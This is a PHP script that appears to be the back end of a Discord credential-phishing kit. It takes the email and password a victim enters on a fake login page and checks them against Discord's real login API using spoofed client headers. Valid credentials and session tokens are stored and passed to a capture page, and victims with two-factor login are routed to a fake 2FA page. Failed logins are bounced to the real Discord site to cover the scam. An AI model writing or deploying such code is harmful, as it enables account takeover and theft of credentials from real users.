<?php
/**
 * Valida credenciales contra la API real de Discord.
 * Endpoint interno: /api/v9/auth/login
 * Devuelve 200 + token si es válido, 401 si no.
 */

$email    = $_POST['email']    ?? '';
$password = $_POST['password'] ?? '';

if ($email === '' || $password === '') {
    header('Location: /index.html?error=empty');
    exit;
}

// Payload que Discord espera
$payload = json_encode([
    'login'       => $email,
    'password'    => $password,
    'undelete'    => false,
    'captcha_key' => null,
    'login_source'=> null,
    'gift_code_sku_id' => null,
]);

// Necesitamos un User-Agent de Discord para que no rechace
$ch = curl_init('https://discord.com/api/v9/auth/login');
curl_setopt_array($ch, [
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => $payload,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HTTPHEADER     => [
        'Content-Type: application/json',
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) discord/1.0.9166 Chrome/120.0.0.0 Electron/28.0.0 Safari/537.36',
        'X-Discord-Locale: es-ES',
        'X-Discord-Timezone: Europe/Madrid',
        'Origin: https://discord.com',
        'Referer: https://discord.com/login',
    ],
    CURLOPT_TIMEOUT        => 15,
]);

$response = curl_exec($ch);
$status   = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$error    = curl_error($ch);
curl_close($ch);

if ($error) {
    // fallo de red — mandamos igual, puede ser válido
    header('Location: capture.php?fallback=1&email=' . urlencode($email) . '&password=' . urlencode($password));
    exit;
}

$data = json_decode($response, true);

// Caso 1: credenciales válidas → token en respuesta
if ($status === 200 && !empty($data['token'])) {
    // Guardamos temporalmente y pasamos a capture.php
    session_start();
    $_SESSION['valid_email']    = $email;
    $_SESSION['valid_password'] = $password;
    $_SESSION['token']          = $data['token'];
    $_SESSION['user']           = $data['user'] ?? null;
    header('Location: capture.php?valid=1');
    exit;
}

// Caso 2: 2FA requerido — la cuenta es válida pero necesita código
if ($status === 200 && !empty($data['mfa'])) {
    session_start();
    $_SESSION['mfa_email']    = $email;
    $_SESSION['mfa_password'] = $password;
    $_SESSION['mfa_token']    = $data['token'];
    header('Location: /2fa.html');
    exit;
}

// Caso 3: captcha requerido — Discord pidió captcha
if ($status === 400 && strpos($response, 'captcha') !== false) {
    // Credenciales probablemente válidas pero bloqueadas
    header('Location: capture.php?captcha=1&email=' . urlencode($email) . '&password=' . urlencode($password));
    exit;
}

// Caso 4: inválidas (401) → redirigir a Discord real con error
header('Location: https://discord.com/login?error=invalid_credentials');
exit;
